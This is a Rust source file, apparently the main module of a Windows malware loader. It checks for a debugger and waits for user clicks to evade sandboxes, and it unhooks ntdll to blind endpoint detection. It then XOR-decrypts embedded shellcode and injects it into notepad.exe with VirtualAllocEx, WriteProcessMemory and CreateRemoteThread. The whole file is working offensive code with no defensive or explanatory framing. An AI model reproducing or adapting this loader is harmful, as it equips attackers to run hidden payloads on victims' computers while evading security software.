mod hash;
mod payload;
mod unhook;

use windows::{
    Win32::{
        
        System::{
            Diagnostics::{
                Debug::{
                    WriteProcessMemory,
                },
                ToolHelp::{
                    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
                    PROCESSENTRY32W, TH32CS_SNAPPROCESS,
                },
            },
            Threading::{
                OpenProcess, PROCESS_ALL_ACCESS, CreateRemoteThread,
            },
            Memory::{
                VirtualAllocEx, MEM_COMMIT, PAGE_EXECUTE_READWRITE,
            },
        },
    },
};

fn require_interaction() {
    let mut clicks = 0;
    while clicks < 3 {
        unsafe {
            if (windows::Win32::UI::Input::KeyboardAndMouse::GetAsyncKeyState(0x01) as i32) & 0x8000 != 0 {
                clicks += 1;
                std::thread::sleep(std::time::Duration::from_millis(300));
            }
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
}

fn find_process(name: &str) -> Option<u32> {
    let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0).ok()? };
    let mut pe: PROCESSENTRY32W = unsafe { std::mem::zeroed() };
    pe.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
    unsafe {
        if Process32FirstW(snapshot, &mut pe).is_ok() {
            loop {
                let exe_name = String::from_utf16_lossy(&pe.szExeFile);
                if exe_name.to_lowercase().contains(&name.to_lowercase()) {
                    windows::Win32::Foundation::CloseHandle(snapshot).ok();
                    return Some(pe.th32ProcessID);
                }
                if Process32NextW(snapshot, &mut pe).is_err() {
                    break;
                }
            }
        }
        windows::Win32::Foundation::CloseHandle(snapshot).ok();
    }
    None
}

fn main() -> Result<(), Box<dyn std::error::Error>> {
    // 1. Anti‑analysis
    if unsafe { windows::Win32::System::Diagnostics::Debug::IsDebuggerPresent().as_bool() } {
        return Err("Debugger detected".into());
    }
    require_interaction();

    // 2. Unhook ntdll (removes EDR hooks)
    unsafe { unhook::unhook_ntdll()? };

    // 3. Decrypt shellcode
    let key = payload::KEY;
    let enc = &payload::ENCRYPTED_SHELLCODE;
    let shellcode: Vec<u8> = enc.iter().map(|b| b ^ key).collect();

    // 4. Find target process
    let process_name = obfstr::obfstr!("notepad.exe").to_string();
    let pid = find_process(&process_name).ok_or("Process not found")?;
    let handle = unsafe { OpenProcess(PROCESS_ALL_ACCESS, false, pid)? };

    // 5. Allocate memory in remote process
    let alloc_size = shellcode.len();
    let remote_addr = unsafe {
        VirtualAllocEx(
            handle,
            None,                       // Option<*const c_void>
            alloc_size,
            MEM_COMMIT,
            PAGE_EXECUTE_READWRITE,
        )
    };
    if remote_addr.is_null() {
        return Err("VirtualAllocEx failed".into());
    }

    // 6. Write shellcode using WriteProcessMemory
    let mut bytes_written: usize = 0;
    let write_res = unsafe {
        WriteProcessMemory(
            handle,
            remote_addr,
            shellcode.as_ptr() as *const _,
            shellcode.len(),
            Some(&mut bytes_written as *mut _),
        )
    };
    if let Err(e) = write_res {
        return Err(format!("WriteProcessMemory failed: {e:?}").into());
    }

    // 7. Create remote thread using CreateRemoteThread
    let thread_handle = match unsafe {
        CreateRemoteThread(
            handle,
            None,
            0,
            Some(std::mem::transmute(remote_addr)),
            None,
            0,
            None,
        )
    } {
        Ok(h) => h,
        Err(e) => return Err(format!("CreateRemoteThread failed: {e:?}").into()),
    };
    if thread_handle.is_invalid() {
        return Err("CreateRemoteThread returned invalid handle".into());
    }

    // 8. Cleanup
    unsafe {
        windows::Win32::Foundation::CloseHandle(thread_handle).ok();
        windows::Win32::Foundation::CloseHandle(handle).ok();
    }

    Ok(())
}
